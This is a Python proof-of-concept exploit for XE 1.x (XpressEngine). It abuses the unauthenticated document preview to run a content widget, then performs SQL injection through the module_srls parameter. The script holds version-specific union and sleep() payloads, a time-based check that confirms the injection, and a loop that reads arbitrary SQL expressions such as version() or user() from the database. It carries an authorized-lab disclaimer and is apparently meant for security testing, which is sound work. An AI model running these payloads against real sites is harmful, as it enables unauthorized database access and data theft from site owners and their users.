#!/usr/bin/env python3
"""XE 1.x: anonymous post preview -> widget execution -> SQL injection through the content widget's module_srls.

Use only against a local lab you started yourself (docker-compose.yml) or a target you are authorized to test.

  python3 poc.py http://127.0.0.1:8202
  python3 poc.py http://127.0.0.1:8202 --expr "user()"
"""
import argparse
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

WIDGET = ('<img widget="content" skin="default" content_type="document" module_srls="%s" '
          'list_type="normal" tab_type="none" markup_type="table" list_count="1" '
          'option_view="title" show_browser_title="Y" />')

# The number of closing parentheses and the whitespace handling depend on the query builder.
#   1.4.x          : where (module_srl in (VALUE))  -> the value goes in as is
#   1.5.0~1.5.1.10 : where module_srl in (VALUE)    -> the value goes in with all spaces removed
STYLES = {
    "1.4": {
        "sleep": "0)) union select sleep(%d),0,0,0,0#",
        "read": "0)) union select 0,%d,0x71,concat(0x5b5b,(%s),0x5d5d),0#",
    },
    "1.5": {
        "sleep": "0)union(select(sleep(%d)),0,0,0,0)#",
        "read": "0)union(select(0),%d,0x71,concat(0x5b5b,(%s),0x5d5d),0)#",
    },
}


def preview(base, module_srls, timeout=30):
    """Send one widget to the preview and return (body, elapsed seconds)."""
    # Sent as GET: from 1.5 on, POST requests get a Referer check.
    query = urllib.parse.urlencode({
        "module": "document",
        "act": "dispDocumentPreview",
        "content": WIDGET % module_srls,
    })
    req = urllib.request.Request(base + "/index.php?" + query)
    started = time.time()
    try:
        with urllib.request.urlopen(req, timeout=timeout) as res:
            body = res.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", "replace")
    return body, time.time() - started


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("url", help="XE address (e.g. http://127.0.0.1:8202)")
    ap.add_argument("--expr", default="version()", help='SQL expression to read. Quotes and ">" cannot be used (default: version())')
    ap.add_argument("--module-srl", type=int, help="number of a module that has posts. Scans 1-200 when omitted")
    ap.add_argument("--delay", type=int, default=3, help="seconds for the time-delay check (default: 3)")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    # 1. Does the preview execute a widget without login? (the part XEVE-17-019 closed)
    #    An empty module_srls pulls posts from every module of the site.
    body, base_time = preview(base, "")
    if "widgetContainer" not in body:
        print("[-] The preview does not execute widgets (1.8.35 or later, or not XE)")
        return 1
    print("[+] The widget executes in the preview without logging in")

    # 2. Does module_srls reach the SQL as is? Checked with sleep()
    style = None
    for name, payloads in STYLES.items():
        _, took = preview(base, payloads["sleep"] % args.delay)
        if took >= base_time + args.delay * 0.8:
            style = name
            print("[+] SQL injection confirmed (%s style): the sleep(%d) request took %.1fs (normally %.1fs)"
                  % (name, args.delay, took, base_time))
            break
    if style is None:
        print("[-] SQL injection does not work (1.5.1.11 or later)")
        return 2

    # 3. Read a value: a union builds a fake module row that carries the result in the board-name position.
    #    It only shows on screen when given the number of a module that has at least one post.
    expr = args.expr
    if style == "1.5":
        expr = re.sub(r"\s+", "/**/", expr.strip())
    candidates = [args.module_srl] if args.module_srl else range(1, 201)
    for srl in candidates:
        body, _ = preview(base, STYLES[style]["read"] % (srl, expr))
        found = re.search(r"\[\[(.*?)\]\]", body, re.S)
        if found:
            print("[+] Read from module_srl %d: %s = %s" % (srl, args.expr, found.group(1)))
            return 0
    print("[!] Could not get the value on screen: no module with posts found (set --module-srl). The injection itself was confirmed in step 2")
    return 0


if __name__ == "__main__":
    sys.exit(main())
